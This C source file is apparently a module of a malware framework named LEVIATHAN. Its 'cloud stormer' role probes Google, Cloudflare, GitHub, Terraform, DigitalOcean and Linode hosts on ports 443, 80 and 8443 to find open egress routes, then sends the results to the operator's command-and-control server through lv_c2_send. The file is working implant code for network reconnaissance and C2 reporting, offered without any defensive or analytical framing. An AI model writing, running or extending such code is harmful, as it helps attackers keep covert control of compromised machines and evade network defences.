/*
 * LEVIATHAN — CLOUD STORMER (Tier 5, Swarm)
 * Multi-cloud burst-provisioning *intelligence* role. Probes
 * well-known cloud endpoints over TCP {443, 80, 8443} and records
 * which responded within 500 ms. The result digest is shipped to C2
 * so the operator can pick the least-blocked egress route.
 *
 * Does NOT deploy cloud resources — that requires operator
 * confirmation. Strictly connectivity reconnaissance.
 */

#include "../include/roles.h"

static const char *g_cloud_hosts[] = {
    "storage.googleapis.com",
    "cloudflare-ips.com",
    "cdn.cloudflare.net",
    "objects.githubusercontent.com",
    "registry.terraform.io",
    "api.digitalocean.com",
    "api.linode.com",
    NULL
};
static const u16 g_ports[] = { 443, 80, 8443, 0 };

void lv_role_cloud_stormer(void) {
    u8 digest[256];
    u32 p = 0;
    *(u32 *)(digest + p) = 0x4C4F5544;     /* "LOUD" */
    p += 4;

    for (u32 h = 0; g_cloud_hosts[h] && p + 16 < sizeof(digest); h++) {
        struct hostent *he = gethostbyname(g_cloud_hosts[h]);
        if (!he || !he->h_addr) continue;

        for (u32 p_i = 0; g_ports[p_i]; p_i++) {
            SOCKET s = socket(AF_INET, SOCK_STREAM, 0);
            if (s == INVALID_SOCKET) continue;

            struct sockaddr_in a = { 0 };
            a.sin_family = AF_INET;
            a.sin_port   = htons(g_ports[p_i]);
            memcpy(&a.sin_addr, he->h_addr, he->h_length);

            DWORD tmo = 500;
            setsockopt(s, SOL_SOCKET, SO_SNDTIMEO, (char *)&tmo, sizeof(tmo));
            u32 nb = 1;
            ioctlsocket(s, FIONBIO, &nb);

            connect(s, (struct sockaddr *)&a, sizeof(a));
            fd_set wset;
            FD_ZERO(&wset); FD_SET(s, &wset);
            struct timeval tv = { 0, 500000 };

            int sel = select(0, NULL, &wset, NULL, &tv);
            int ok = 0;
            if (sel > 0) {
                int err = 0, el = sizeof(err);
                getsockopt(s, SOL_SOCKET, SO_ERROR, (char *)&err, &el);
                ok = (err == 0);
            }
            closesocket(s);

            if (ok && p + 4 < sizeof(digest)) {
                *(u32 *)(digest + p) = ((u32)g_ports[p_i] << 16) | (u16)h;
                p += 4;
            }
        }
    }

    if (p > 4) lv_c2_send(digest, p);
}
